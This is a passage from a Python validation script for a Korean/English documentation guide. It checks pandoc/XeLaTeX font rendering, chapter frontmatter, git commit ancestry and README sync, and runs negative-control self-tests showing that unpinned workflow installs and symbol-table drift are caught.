        pre_file.write_text(pre_macros, encoding="utf-8")

        tex_res = subprocess.run(
            [pandoc, "-f", "markdown", "-t", "latex", "--lua-filter", str(lua_path)],
            input=sample_md,
            text=True,
            capture_output=True,
            check=False,
        )
        if tex_res.returncode != 0:
            errors.append(f"pandoc latex filter test failed: {tex_res.stderr.strip()}")
        else:
            tex_out = tex_res.stdout
            # Pandoc latex writer normalizes `—` to `---` and `…` to `\ldots{}` while keeping raw UTF-8 symbols intact.
            expected_candidates = (
                "{제목 § · α — • … ′ ₁ ℕ ⊢ ► ⟦y⟧ ⤇ ascii\\_code 기호}",
                "{제목 § · α --- • \\ldots{} ′ ₁ ℕ ⊢ ► ⟦y⟧ ⤇ ascii\\_code 기호}",
                "{제목 § · α --- • \\ldots ′ ₁ ℕ ⊢ ► ⟦y⟧ ⤇ ascii\\_code 기호}",
            )
            if not any(cand in tex_out for cand in expected_candidates):
                errors.append(f"PDF bookmark lost symbol in Header output: {tex_out[:280]!r}")
            if "a ~b" not in tex_out:
                errors.append("Inline Code failed to preserve consecutive spaces (`a ~b`)")
            if "numbers=left,numbersep=6pt,firstnumber=10" not in tex_out:
                errors.append("CodeBlock failed to preserve `.numberLines` and `startFrom` attributes")
            if "lean \\gsym{·} Sample.lean" not in tex_out:
                errors.append("CodeBlock failed to render fence language and title badge via \\gsym{·}")
            if "lean · Sample.lean" in tex_out:
                errors.append("CodeBlock badge emitted plain `·` instead of symbol-font `\\gsym{·}`")
            for needle, label in (
                ("\\gmsym{", "CodeBlock symbol run (\\gmsym)"),
                ("\\gmhan{", "CodeBlock Korean run (\\gmhan)"),
                ("\\guidesymmono", "inline Code symbol run (\\guidesymmono)"),
                ("\\guidehanmono", "inline Code Korean run (\\guidehanmono)"),
            ):
                if needle not in tex_out:
                    errors.append(f"PDF filter output missing pinned routing macro for {label}")
            if (
                "\\begin{Verbatim}[commandchars=\\\\\\{\\},fontsize=\\small,frame=leftline,framerule=0.6pt,rulecolor=\\color{guiderule},xleftmargin=4pt,framesep=6pt]\n\\end{Verbatim}"
                not in tex_out
            ):
                errors.append("Empty CodeBlock produced unexpected blank line inside Verbatim")

        out_pdf = td / "positive.pdf"
        pos_res = subprocess.run(
            [
                pandoc,
                "-f",
                "markdown",
                "--pdf-engine=xelatex",
                "-V",
                "documentclass=report",
                "-V",
                "colorlinks=true",
                "--toc",
                "-H",
                str(pre_file),
                "-H",
                str(header_path),
                "--lua-filter",
                str(lua_path),
                "-o",
                str(out_pdf),
            ],
            input=sample_md,
            text=True,
            capture_output=True,
            check=False,
        )
        if pos_res.returncode != 0 or not out_pdf.is_file():
            errors.append(f"Positive XeLaTeX compile failed: {pos_res.stderr.strip()}")

        # Actual font usage assertion via a standalone XeLaTeX run and a post-header
        # spy file that logs the real font family selected by each macro (the
        # pandoc temp log is not retained).
        font_tex = td / "font_probe.tex"
        font_spy_file = td / "font_spy.tex"
        font_spy_file.write_text(font_spy_tex, encoding="utf-8")
        font_gen = subprocess.run(
            [
                pandoc,
                "-s",
                "-f",
                "markdown",
                "-t",
                "latex",
                "-V",
                "documentclass=report",
                "-V",
                "colorlinks=true",
                "-H",
                str(pre_file),
                "-H",
                str(header_path),
                "-H",
                str(font_spy_file),
                "-o",
                str(font_tex),
            ],
            input=font_probe_md,
            text=True,
            capture_output=True,
            check=False,
        )
        if font_gen.returncode != 0 or not font_tex.is_file():
            errors.append(f"Font probe LaTeX generation failed: {font_gen.stderr.strip()}")
        else:
            font_xe = subprocess.run(
                [xelatex, "-interaction=nonstopmode", "-halt-on-error", font_tex.name],
                cwd=td,
                text=True,
                capture_output=True,
                check=False,
            )
            if font_xe.returncode != 0:
                errors.append(f"Font probe XeLaTeX compile failed: {(font_xe.stdout or font_xe.stderr)[-800:]}")
            else:
                log_path = td / "font_probe.log"
                log_text = log_path.read_text(encoding="utf-8", errors="replace") if log_path.is_file() else ""
                for tag, required, forbidden in (
                    ("gsym", ("dejavusans",), ("dejavusansmono",)),
                    ("gmsym", ("dejavusans",), ("dejavusansmono",)),
                    ("gmhan", ("noto", "mono", "cjk"), ()),
                    ("interchar", ("dejavusans",), ("dejavusansmono",)),
                ):
                    matches = re.findall(
                        rf"GUIDE-FONT-SPY:{tag}=([^\r\n]+)", log_text
                    )
                    if not matches:
                        errors.append(f"Font probe log missing for `{tag}` (macro did not switch font)")
                        continue
                    compact_box = "".join(matches[-1].split()).lower()
                    missing_fonts = [frag for frag in required if frag not in compact_box]
                    if missing_fonts or any(frag in compact_box for frag in forbidden):
                        errors.append(
                            f"Font probe `{tag}` did not typeset in expected font family "
                            f"(missing {missing_fonts}; actual font: {compact_box[:200]!r})"
                        )


        bad_pre = td / "bad_pre.tex"
        bad_pre.write_text(
            "\n".join(line for line in pre_macros.splitlines() if "guidechapprefix" not in line) + "\n",
            encoding="utf-8",
        )
        neg_macro = subprocess.run(
            [
                pandoc,
                "-f",
                "markdown",
                "--pdf-engine=xelatex",
                "-V",
                "documentclass=report",
                "-H",
                str(bad_pre),
                "-H",
                str(header_path),
                "-o",
                str(td / "neg_macro.pdf"),
            ],
            input="# Unnumbered {.unnumbered}\n\nHello\n",
            text=True,
            capture_output=True,
            check=False,
        )
        if neg_macro.returncode == 0:
            errors.append("Negative control failed: missing \\guidechapprefix macro silently succeeded")

        unmapped_pre = td / "unmapped_pre.tex"
        unmapped_pre.write_text(
            pre_macros.replace("Noto Sans CJK KR Bold", "DejaVu Sans Mono").replace(
                "Noto Sans CJK KR", "DejaVu Sans Mono"
            ),
            encoding="utf-8",
        )
        neg_glyph = subprocess.run(
            [
                pandoc,
                "-f",
                "markdown",
                "--pdf-engine=xelatex",
                "-V",
                "documentclass=report",
                "-H",
                str(unmapped_pre),
                "-H",
                str(header_path),
                "-o",
                str(td / "neg_glyph.pdf"),
            ],
            input="한글 본문 글리프 누락 시험\n",
            text=True,
            capture_output=True,
            check=False,
        )
        if neg_glyph.returncode == 0:
            errors.append("Negative control failed: missing glyph silently succeeded despite \\tracinglostchars=3")

    return errors


def git_commit_is_ancestor(root: pathlib.Path, rev: str) -> bool | None:
    if not (root / ".git").exists():
        return None
    shallow = subprocess.run(
        ["git", "rev-parse", "--is-shallow-repository"],
        cwd=root,
        capture_output=True,
        text=True,
        check=False,
    )
    if shallow.returncode == 0 and shallow.stdout.strip() == "true":
        return None
    chk = subprocess.run(
        ["git", "cat-file", "-e", f"{rev}^{{commit}}"],
        cwd=root,
        capture_output=True,
        text=True,
        check=False,
    )
    if chk.returncode != 0:
        return False
    anc = subprocess.run(
        ["git", "merge-base", "--is-ancestor", rev, "HEAD"],
        cwd=root,
        capture_output=True,
        text=True,
        check=False,
    )
    return anc.returncode == 0


def check_guide_tree(
    root: pathlib.Path,
    write: bool = False,
    quiet: bool = False,
    min_chapter_pairs: int = MIN_CHAPTER_PAIRS,
    min_glossary_sections: int = MIN_GLOSSARY_SECTIONS,
    min_glossary_terms: int = MIN_GLOSSARY_TERMS,
) -> tuple[list[str], dict[str, list[dict[str, Any]]], dict[str, list[int]]]:
    guide_dir = root / "docs" / "guide"
    errors: list[str] = []
    chapters_by_lang: dict[str, list[dict[str, Any]]] = {"ko": [], "en": []}
    glossary_tables: dict[str, list[int]] = {}
    ancestry_cache: dict[str, bool | None] = {}

    if not guide_dir.is_dir():
        return [f"missing guide directory {guide_dir}"], chapters_by_lang, glossary_tables

    for lang in LANGS:
        lang_dir = guide_dir / lang
        if not lang_dir.is_dir():
            errors.append(f"docs/guide/{lang}: directory missing")
            continue
        md_files = sorted(lang_dir.glob("*.md"))
        if len(md_files) < min_chapter_pairs:
            errors.append(
                f"docs/guide/{lang}: found {len(md_files)} chapter file(s), minimum required is {min_chapter_pairs} (vacuous pass forbidden)"
            )
        seen_ids: set[str] = set()
        seen_orders: set[int] = set()
        for p in md_files:
            rel = f"docs/guide/{lang}/{p.name}"
            m = CHAPTER_FILE_RE.match(p.name)
            if not m:
                errors.append(f"{rel}: filename must match NN-slug.md")
                continue
            file_order = int(m.group(1))
            file_id = m.group(2)
            fm, body, body_start = parse_frontmatter(p, rel, errors)
            if not fm or any(req not in fm for req in ("id", "order", "lang", "title", "summary", "updated", "basis_commit", "sources", "keywords")):
                continue

            if fm.get("id") != file_id:
                errors.append(f"{rel}: frontmatter id `{fm.get('id')}` != filename slug `{file_id}`")
            try:
                order_val = int(str(fm.get("order", "")))
            except ValueError:
                errors.append(f"{rel}: frontmatter order `{fm.get('order')}` is not an integer")
                order_val = file_order
            if order_val != file_order:
                errors.append(f"{rel}: frontmatter order `{order_val}` != filename number `{file_order}`")
            if fm.get("lang") != lang:
                errors.append(f"{rel}: frontmatter lang `{fm.get('lang')}` != `{lang}`")
            if not str(fm.get("title", "")).strip():
                errors.append(f"{rel}: empty title")
            if not str(fm.get("summary", "")).strip():
                errors.append(f"{rel}: empty summary")

            upd = str(fm.get("updated", ""))
            if not validate_strict_iso_date(upd):
                errors.append(f"{rel}: invalid strict YYYY-MM-DD calendar date `updated: {upd}`")

            basis = str(fm.get("basis_commit", ""))
            if not HEX_COMMIT_RE.match(basis):
                errors.append(f"{rel}: invalid `basis_commit: {basis}` (must be 7..40 lowercase hex digits)")
            else:
                if basis not in ancestry_cache:
                    ancestry_cache[basis] = git_commit_is_ancestor(root, basis)
                anc = ancestry_cache[basis]
                if anc is None:
                    errors.append(
                        f"{rel}: cannot verify `basis_commit: {basis}` — shallow clone or missing .git "
                        "history would silently skip the ancestor gate (fetch full history; INV-03)"
                    )
                elif anc is False:
                    errors.append(f"{rel}: `basis_commit: {basis}` is missing or not an ancestor of HEAD")

            srcs = fm.get("sources", [])
            if not srcs:
                errors.append(f"{rel}: frontmatter `sources` must not be empty")
            seen_src: set[str] = set()
            for s in srcs:
                prob = validate_norm_source_path(s)
                if prob:
                    errors.append(f"{rel}: invalid source path `{s}` ({prob})")
                if s in seen_src:
                    errors.append(f"{rel}: duplicate source path `{s}`")
                seen_src.add(s)
                for label, pat in RETIRED_PATTERNS:
                    if pat.search(s):
                        errors.append(f"{rel}: frontmatter `sources` contains {label} `{s}`")

            if not fm.get("keywords"):
                errors.append(f"{rel}: frontmatter `keywords` must not be empty")

            if file_id in seen_ids:
                errors.append(f"{rel}: duplicate chapter id `{file_id}`")
            seen_ids.add(file_id)
            if order_val in seen_orders:
                errors.append(f"{rel}: duplicate chapter order `{order_val}`")
            seen_orders.add(order_val)

            h2_count, table_rows = check_markdown_body(rel, body, body_start, fm.get("title"), root, errors)
            if file_id == "glossary":
                glossary_tables[lang] = table_rows

            chapters_by_lang[lang].append(
                {
                    "id": file_id,
                    "order": order_val,
                    "lang": lang,
                    "rel": rel,
                    "title": fm["title"],
                    "summary": fm["summary"],
                    "updated": upd,
                    "basis_commit": basis,
                    "sources": srcs,
                    "keywords": fm["keywords"],
                    "h2": h2_count,
                }
            )

    ko_by_id = {c["id"]: c for c in chapters_by_lang["ko"]}
    en_by_id = {c["id"]: c for c in chapters_by_lang["en"]}
    for cid in sorted(set(ko_by_id) | set(en_by_id)):
        if cid not in ko_by_id:
            errors.append(f"chapter `{cid}` exists in en/ but not ko/")
            continue
        if cid not in en_by_id:
            errors.append(f"chapter `{cid}` exists in ko/ but not en/")
            continue
        ko_c, en_c = ko_by_id[cid], en_by_id[cid]
        if ko_c["order"] != en_c["order"]:
            errors.append(f"chapter `{cid}`: ko order {ko_c['order']} != en order {en_c['order']}")
        if ko_c["sources"] != en_c["sources"]:
            errors.append(f"chapter `{cid}`: ko and en frontmatter `sources` differ")
        if ko_c["updated"] != en_c["updated"]:
            errors.append(
                f"chapter `{cid}`: ko updated `{ko_c['updated']}` != en updated `{en_c['updated']}`"
            )
        if ko_c["basis_commit"] != en_c["basis_commit"]:
            errors.append(
                f"chapter `{cid}`: ko basis_commit `{ko_c['basis_commit']}` != en basis_commit `{en_c['basis_commit']}`"
            )

    if "glossary" not in ko_by_id or "glossary" not in en_by_id:
        errors.append("docs/guide/{ko,en}/90-glossary.md: required `glossary` chapter pair is missing")
    else:
        ko_gl = glossary_tables.get("ko", [])
        en_gl = glossary_tables.get("en", [])
        if len(ko_gl) < min_glossary_sections or sum(ko_gl) < min_glossary_terms:
            errors.append(
                f"docs/guide/ko/90-glossary.md: expected >= {min_glossary_sections} tables and >= {min_glossary_terms} terms, got {ko_gl}"
            )
        if ko_gl != en_gl:
            errors.append(
                f"docs/guide/en/90-glossary.md: glossary table row counts {en_gl} do not match ko/90-glossary.md {ko_gl}"
            )

    readme_path = guide_dir / "README.md"
    maint_path = guide_dir / "MAINTAINING.md"
    if not readme_path.is_file() or not maint_path.is_file():
        errors.append("docs/guide/README.md or MAINTAINING.md missing")
        return errors, chapters_by_lang, glossary_tables

    readme_raw = readme_path.read_text(encoding="utf-8").replace("\r\n", "\n")
    maint_raw = maint_path.read_text(encoding="utf-8").replace("\r\n", "\n")

    check_markdown_body("docs/guide/README.md", readme_raw, 1, None, root, errors)
    check_markdown_body("docs/guide/MAINTAINING.md", maint_raw, 1, None, root, errors)
    check_maintaining_frontmatter_example(maint_raw, errors)

    if ("축약" not in readme_raw and "요약" not in readme_raw) or (
        "concise" not in readme_raw.lower() and "abridged" not in readme_raw.lower()
    ):
        errors.append(
            "docs/guide/README.md: must explicitly disclose that English (`en/`) is a concise/abridged companion edition"
        )

    check_pdf_tools_static(guide_dir, errors)
    check_workflow_pinning(root, errors)

    index_path = guide_dir / "index.json"
    if index_path.is_file() and not write:
        try:
            on_disk_index = json.loads(index_path.read_text(encoding="utf-8"))
            audit_index_json_retired_paths(on_disk_index, root, errors)
        except json.JSONDecodeError as exc:
            errors.append(f"docs/guide/index.json: invalid JSON ({exc})")

    if (not errors or write) and set(ko_by_id) == set(en_by_id) and ko_by_id:
        index_obj = build_index(chapters_by_lang)
        audit_index_json_retired_paths(index_obj, root, errors)
        index_text = json.dumps(index_obj, ensure_ascii=False, indent=2) + "\n"
        toc_block = build_toc(index_obj)
        status_block = build_lang_status_table(chapters_by_lang)

        updated_readme = replace_marker_block(readme_raw, TOC_START, TOC_END, toc_block, errors, "guide-toc")
        updated_readme = replace_marker_block(
            updated_readme, STATUS_START, STATUS_END, status_block, errors, "guide-lang-status"
        )

        if write and not errors:
            index_path.write_text(index_text, encoding="utf-8", newline="\n")
            readme_path.write_text(updated_readme, encoding="utf-8", newline="\n")
            if not quiet:
                print("wrote docs/guide/index.json and docs/guide/README.md")
        else:
            cur_index = index_path.read_text(encoding="utf-8").replace("\r\n", "\n") if index_path.is_file() else ""
            if cur_index != index_text:
                errors.append(
                    "docs/guide/index.json is out of sync with chapter frontmatter (run `python3 scripts/check_guide.py --write`)"
                )
            if readme_raw != updated_readme:
                errors.append(
                    "docs/guide/README.md TOC or language-status table is out of sync (run `python3 scripts/check_guide.py --write`)"
                )

    return errors, chapters_by_lang, glossary_tables


def run_markdown_self_tests(real_root: pathlib.Path) -> list[str]:
    """Positive/negative fixture self-tests proving every mechanical gate catches violations (INV-03/INV-10)."""
    failures: list[str] = []
    for rel in (
        "docs/guide/tools/codeblock.lua",
        "docs/guide/tools/header.tex",
        "docs/guide/MAINTAINING.md",
        ".github/workflows/guide-pdf.yml",
    ):
        if not (real_root / rel).is_file():
            failures.append(f"self-test seed missing: {rel}")
    if failures:
        return failures
    real_lua = (real_root / "docs" / "guide" / "tools" / "codeblock.lua").read_text(encoding="utf-8")
    real_tex = (real_root / "docs" / "guide" / "tools" / "header.tex").read_text(encoding="utf-8")
    real_maint = (real_root / "docs" / "guide" / "MAINTAINING.md").read_text(encoding="utf-8")
    real_wf = (real_root / ".github" / "workflows" / "guide-pdf.yml").read_text(encoding="utf-8")

    def seed_fixture(td: pathlib.Path) -> None:
        for sub in ("docs/guide/ko", "docs/guide/en", "docs/guide/tools", ".github/workflows", "scripts"):
            (td / sub).mkdir(parents=True, exist_ok=True)
        (td / "scripts/check_guide.py").write_text("# stub\n", encoding="utf-8")
        (td / "docs/guide/tools/codeblock.lua").write_text(real_lua, encoding="utf-8")
        (td / "docs/guide/tools/header.tex").write_text(real_tex, encoding="utf-8")
        (td / "docs/guide/MAINTAINING.md").write_text(real_maint, encoding="utf-8")
        # Seed from the real workflow so pinned SHAs cannot drift from the fixture.
        (td / ".github/workflows/guide-pdf.yml").write_text(real_wf, encoding="utf-8")
        for lang, t0, t90 in (("ko", "머리말", "용어집"), ("en", "Preface", "Glossary")):
            (td / f"docs/guide/{lang}/00-preface.md").write_text(
                f"---\nid: preface\norder: 0\nlang: {lang}\ntitle: {t0}\nsummary: s\n"
                "updated: 2026-12-19\nbasis_commit: d2866da6823b\nsources:\n  - crates/klaw-build/src/main.rs\n"
                f"keywords:\n  - k\n---\n\n# {t0}\n\n## 1. 개요\n\n| A | B |\n|---|---|\n| 1 | 2 |\n",
                encoding="utf-8",
            )
            (td / f"docs/guide/{lang}/90-glossary.md").write_text(
                f"---\nid: glossary\norder: 90\nlang: {lang}\ntitle: {t90}\nsummary: g\n"
                "updated: 2026-12-19\nbasis_commit: d2866da6823b\nsources:\n  - docs/RIGOR.md\n"
                f"keywords:\n  - g\n---\n\n# {t90}\n\n## 1. S1\n\n| T | D |\n|---|---|\n| a | b |\n\n"
                "## 2. S2\n\n| T | D |\n|---|---|\n| c | d |\n",
                encoding="utf-8",
            )
        (td / "docs/guide/CHANGELOG.md").write_text(
            "# Changelog\n\n## 2026-12-19\n\n- [preface] seed fixture (#12)\n",
            encoding="utf-8",
        )
        (td / "docs/guide/README.md").write_text(
            "# Guide\n\n한국어 상세본과 영어 핵심 요약(concise companion) 판본 안내입니다.\n\n"
            f"{TOC_START}\n{TOC_END}\n\n## 언어별 상태\n\n{STATUS_START}\n{STATUS_END}\n",
            encoding="utf-8",
        )
        # Real non-shallow git history so the basis_commit ancestor gate is
        # actually exercised instead of silently skipped (INV-03).
        git_base = ["git", "-c", "user.name=self-test", "-c", "user.email=self-test@example.invalid"]
        subprocess.run(["git", "init", "-q"], cwd=td, check=True)
        subprocess.run([*git_base, "add", "-A"], cwd=td, check=True)
        subprocess.run([*git_base, "commit", "-qm", "seed"], cwd=td, check=True)
        seed_ancestor = subprocess.run(
            ["git", "rev-parse", "HEAD"], cwd=td, capture_output=True, text=True, check=True
        ).stdout.strip()[:12]
        for chapter in sorted((td / "docs/guide").glob("*/*.md")):
            chapter.write_text(
                chapter.read_text(encoding="utf-8").replace(
                    "basis_commit: d2866da6823b", f"basis_commit: {seed_ancestor}"
                ),
                encoding="utf-8",
            )
        subprocess.run([*git_base, "add", "-A"], cwd=td, check=True)
        subprocess.run([*git_base, "commit", "-qm", "seed-frontmatter"], cwd=td, check=True)
        errs, _, _ = check_guide_tree(td, write=True, quiet=True, min_chapter_pairs=2, min_glossary_sections=2, min_glossary_terms=2)
        if errs:
            failures.extend(f"self-test baseline `--write` failed: {e}" for e in errs)

    with _SafeTemporaryDirectory() as base_str:
        base = pathlib.Path(base_str)

        # Positive baseline. If seeding/baseline fails, the real tree already
        # violates a gate: report those errors directly and stop, instead of
        # running negative cases on a broken fixture and dying with a
        # traceback (e.g. missing index.json) that hides the FAIL list.
        pos_dir = base / "pos"
        seed_fixture(pos_dir)
        if failures:
            return failures
        pos_errs, _, _ = check_guide_tree(
            pos_dir, write=False, min_chapter_pairs=2, min_glossary_sections=2, min_glossary_terms=2
        )
        if pos_errs:
            return [f"self-test positive baseline failed: {e}" for e in pos_errs]

        def expect_fail(case_name: str, mutate_fn: Any, expect: str, min_pairs: int = 2) -> None:
            case_dir = base / case_name
            shutil.copytree(pos_dir, case_dir)
            mutate_fn(case_dir)
            errs, _, _ = check_guide_tree(
                case_dir, write=False, min_chapter_pairs=min_pairs, min_glossary_sections=2, min_glossary_terms=2
            )
            if not errs:
                failures.append(f"self-test negative control `{case_name}` unexpectedly passed")
            elif not any(expect in e for e in errs):
                failures.append(
                    f"self-test negative control `{case_name}` failed without expected error {expect!r}: {errs}"
                )

        # 1. Vacuous / insufficient chapter count
        expect_fail("neg_min_chapters", lambda d: None, "minimum required is 21", min_pairs=21)
        # 2. Missing glossary pair
        expect_fail(
            "neg_missing_glossary",
            lambda d: ((d / "docs/guide/ko/90-glossary.md").unlink(), (d / "docs/guide/en/90-glossary.md").unlink()),
            "glossary",
            min_pairs=1,
        )
        # 3. Glossary row drift
        expect_fail(
            "neg_glossary_drift",
            lambda d: (d / "docs/guide/en/90-glossary.md").write_text(
                (d / "docs/guide/en/90-glossary.md").read_text(encoding="utf-8") + "| extra | row |\n",
                encoding="utf-8",
            ),
            "glossary"
        )
        # 4. Duplicate heading anchor slug
        expect_fail(
            "neg_dup_slug",
            lambda d: (d / "docs/guide/ko/00-preface.md").write_text(
                (d / "docs/guide/ko/00-preface.md").read_text(encoding="utf-8") + "\n### 원칙\n\n본문\n\n### 원칙\n",
                encoding="utf-8",
            ),
            "duplicate heading anchor"
        )
        # 5. Broken table column count
        expect_fail(
            "neg_table_cols",
            lambda d: (d / "docs/guide/ko/00-preface.md").write_text(
                (d / "docs/guide/ko/00-preface.md").read_text(encoding="utf-8") + "| 1 | 2 | 3 |\n",
                encoding="utf-8",
            ),
            "columns"
        )
        # 6. Retired Python / legacy rust/ path in chapter body
        expect_fail(
            "neg_retired_path",
            lambda d: (d / "docs/guide/en/00-preface.md").write_text(
                (d / "docs/guide/en/00-preface.md").read_text(encoding="utf-8") + "\nRun `python3 ksem/old.py`.\n",
                encoding="utf-8",
            ),
            "retired"
        )
        # 7. Retired path injected into non-allowlisted index.json field
        def inject_bad_index(d: pathlib.Path) -> None:
            idx_p = d / "docs/guide/index.json"
            obj = json.loads(idx_p.read_text(encoding="utf-8"))
            obj["about"] = "legacy rust/klaw-db/src/lib.rs reference"
            idx_p.write_text(json.dumps(obj, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")

        expect_fail("neg_index_retired", inject_bad_index, "retired")
        # 8. Stale corpus figure
        expect_fail(
            "neg_stale_figure",
            lambda d: (d / "docs/guide/ko/00-preface.md").write_text(
                (d / "docs/guide/ko/00-preface.md").read_text(encoding="utf-8") + "\n코퍼스 29,508건 (96.75%).\n",
                encoding="utf-8",
            ),
            "stale"
        )
        # 9. README TOC/status desync
        expect_fail(
            "neg_readme_desync",
            lambda d: (d / "docs/guide/README.md").write_text(
                (d / "docs/guide/README.md").read_text(encoding="utf-8").replace("00-preface.md", "99-stale.md"),
                encoding="utf-8",
            ),
            "README"
        )
        # 10. Lua vs header.tex symbol range drift
        expect_fail(
            "neg_sym_drift",
            lambda d: (d / "docs/guide/tools/header.tex").write_text(
                (d / "docs/guide/tools/header.tex")
                .read_text(encoding="utf-8")
                .replace('\\XeTeXcharclass"00B7=\\guidesymclass\n', ""),
                encoding="utf-8",
            ),
            "diverge"
        )
        # 11. Compact non-ISO date `20261219` and unquoted inline `#` comment
        expect_fail(
            "neg_compact_date",
            lambda d: (d / "docs/guide/ko/00-preface.md").write_text(
                (d / "docs/guide/ko/00-preface.md")
                .read_text(encoding="utf-8")
                .replace("updated: 2026-12-19", "updated: 20261219"),
                encoding="utf-8",
            ),
            "updated"
        )
        expect_fail(
            "neg_inline_yaml_comment",
            lambda d: (d / "docs/guide/ko/00-preface.md").write_text(
                (d / "docs/guide/ko/00-preface.md")
                .read_text(encoding="utf-8")
                .replace("order: 0", "order: 0 # inline comment"),
                encoding="utf-8",
            ),
            "inline"
        )
        # 12. Workflow pinning bypass forms (INV-08/03)
        def wf_mutate(old: str, new: str) -> Any:
            def fn(d: pathlib.Path) -> None:
                p = d / ".github/workflows/guide-pdf.yml"
                p.write_text(p.read_text(encoding="utf-8").replace(old, new), encoding="utf-8")
            return fn

        expect_fail(
            "neg_wf_branch_eq",
            wf_mutate('--rev "${KLAW_LEAN4_REV}"', "--branch=main"),
            "--branch",
        )
        expect_fail(
            "neg_wf_missing",
            lambda d: (d / ".github/workflows/guide-pdf.yml").unlink(),
            "missing (pinning gate",
        )
        expect_fail(
            "neg_wf_fetch_branch",
            wf_mutate('fetch --depth 1 origin "${rev}"', "fetch --depth 1 origin main"),
            "fetch must target",
        )
        expect_fail(
            "neg_wf_literal_rev",
            wf_mutate('--rev "${KLAW_LEAN4_REV}"', "--rev main"),
            "every `cargo install` must pin --rev",
        )
        expect_fail(
            "neg_wf_action_tag",
            lambda d: (d / ".github/workflows/guide-pdf.yml").write_text(
                re.sub(
                    r"uses: actions/checkout@[0-9a-f]{40}",
                    "uses: actions/checkout@v4",
                    (d / ".github/workflows/guide-pdf.yml").read_text(encoding="utf-8"),
                ),
                encoding="utf-8",
            ),
            "must be pinned to a 40-char",
        )
        # 13. Symbol parser bypass forms
        expect_fail(
            "neg_tex_spaced_sym",
            lambda d: (d / "docs/guide/tools/header.tex").write_text(
                (d / "docs/guide/tools/header.tex").read_text(encoding="utf-8")
                + '\n\\XeTeXcharclass "00A9 = \\guidesymclass\n',
                encoding="utf-8",
            ),
            "diverge",
        )
        expect_fail(
            "neg_lua_decimal_sym",
            lambda d: (d / "docs/guide/tools/codeblock.lua").write_text(
                (d / "docs/guide/tools/codeblock.lua")
                .read_text(encoding="utf-8")
                .replace("if SYM_SINGLE[cp] then return true end",
                         "if SYM_SINGLE[cp] or cp == 9731 then return true end"),
                encoding="utf-8",
            ),
            "pinned canonical form",
        )
        # 13b. Round-2 gate bypasses: env override, rev reassignment, cross-workflow
        # action tags, Lua helper/mutation, and TeX loop step.
        expect_fail(
            "neg_wf_env_override",
            wf_mutate(
                "      - name: Install klaw-tools at pinned revision\n",
                "      - name: Install klaw-tools at pinned revision\n"
                "        env:\n"
                "          KLAW_LEAN4_REV: main\n",
            ),
            "must be declared exactly once at top-level env",
        )
        expect_fail(
            "neg_wf_rev_reassign",
            wf_mutate(
                '            repo="${spec%%:*}"\n',
                "            rev=main\n"
                '            repo="${spec%%:*}"\n',
            ),
            "`rev` may only be assigned once",
        )

        def add_ci_unpinned(d: pathlib.Path) -> None:
            (d / ".github/workflows/ci.yml").write_text(
                "name: CI\njobs:\n  check:\n    steps:\n      - uses: actions/checkout@v4\n",
                encoding="utf-8",
            )

        expect_fail(
            "neg_wf_ci_action_tag",
            add_ci_unpinned,
            "must be pinned to a 40-char commit SHA",
        )
        expect_fail(
            "neg_wf_unpinned_install",
            wf_mutate(
                "      - name: Check guide mechanical invariants and self-tests\n",
                "      - name: Extra install\n"
                "        run: cargo install --git https://github.com/klaw-lean4/klaw-lean4 klaw-tools --locked\n"
                "      - name: Check guide mechanical invariants and self-tests\n",
            ),
            "every `cargo install` must pin --rev",
        )
        expect_fail(
            "neg_lua_helper_sym",
            lambda d: (d / "docs/guide/tools/codeblock.lua").write_text(
                (d / "docs/guide/tools/codeblock.lua")
                .read_text(encoding="utf-8")
                .replace(
                    "local function is_sym(cp)\n",
                    "local function extra_sym(cp)\n  return cp == 9731\nend\n\nlocal function is_sym(cp)\n",
                )
                .replace(
                    "if SYM_SINGLE[cp] then return true end",
                    "if SYM_SINGLE[cp] or extra_sym(cp) then return true end",
                ),
                encoding="utf-8",
            ),
            "pinned canonical form",
        )
        expect_fail(
            "neg_lua_table_mutation",
            lambda d: (d / "docs/guide/tools/codeblock.lua").write_text(
                (d / "docs/guide/tools/codeblock.lua")
                .read_text(encoding="utf-8")
                .replace(
                    "local SYM_RANGES = {",
                    "SYM_SINGLE[0x00A9] = true\nlocal SYM_RANGES = {",
                ),
                encoding="utf-8",
            ),
            "no alias/metatable/mutation",
        )
        expect_fail(
            "neg_tex_loop_step",
            lambda d: (d / "docs/guide/tools/header.tex").write_text(
                (d / "docs/guide/tools/header.tex")
                .read_text(encoding="utf-8")
                .replace(
                    r'\ifnum\@tempcnta<"03FF \advance\@tempcnta by 1',
                    r'\ifnum\@tempcnta<"03FF \advance\@tempcnta by 2',
                ),
                encoding="utf-8",
            ),
            "pinned canonical charclass",
        )
        # 13c. Round-3 gate bypasses: folded/toolchain cargo, git -C/URL
        # fetch, quoted uses, local composite actions, Lua alias/metatable/
        # helper-semantics, TeX loop-body reassignment, spec reassignment.
        def wf_append(text: str, fname: str = "guide-pdf.yml") -> Any:
            def fn(d: pathlib.Path) -> None:
                pth = d / ".github/workflows" / fname
                existing = pth.read_text(encoding="utf-8") if pth.is_file() else "name: fixture\njobs:\n  check:\n    steps:\n"
                pth.write_text(existing + text, encoding="utf-8")
            return fn

        expect_fail(
            "neg_wf_cargo_continuation",
            wf_append(
                "      - name: Extra install\n"
                "        run: |\n"
                "          cargo \\\n"
                "            install --git https://github.com/klaw-lean4/klaw-lean4 klaw-tools --locked\n"
            ),
            "every `cargo install` must pin --rev",
        )
        expect_fail(
            "neg_wf_cargo_toolchain",
            wf_append(
                "      - name: Extra install\n"
                "        run: cargo +stable install --git https://github.com/klaw-lean4/klaw-lean4 klaw-tools --locked\n"
            ),
            "every `cargo install` must pin --rev",
        )
        expect_fail(
            "neg_wf_ci_cargo_unpinned",
            wf_append(
                "      - name: Extra install\n"
                "        run: cargo install --git https://github.com/klaw-lean4/klaw-lean4 klaw-tools --locked\n",
                fname="ci.yml",
            ),
            "every `cargo install` must pin --rev",
        )
        expect_fail(
            "neg_wf_git_c_clone",
            wf_append(
                "      - name: Extra clone\n"
                "        run: git -C /tmp clone https://github.com/klaw-lean4/klaw-lean4\n"
            ),
            "only `git clone --local`",
        )
        expect_fail(
            "neg_wf_url_fetch",
            wf_append(
                "      - name: Extra fetch\n"
                "        run: |\n"
                "          git -C /tmp/x fetch --depth 1 https://github.com/klaw-lean4/klaw-lean4 main\n"
                "          git -C /tmp/x checkout --detach FETCH_HEAD\n"
            ),
            "fetch must target only the pinned sibling revision",
        )
        expect_fail(
            "neg_wf_quoted_uses",
            wf_append('      - "uses": actions/checkout@v4\n'),
            "must be pinned to a 40-char commit SHA",
        )
        expect_fail(
            "neg_wf_spaced_uses",
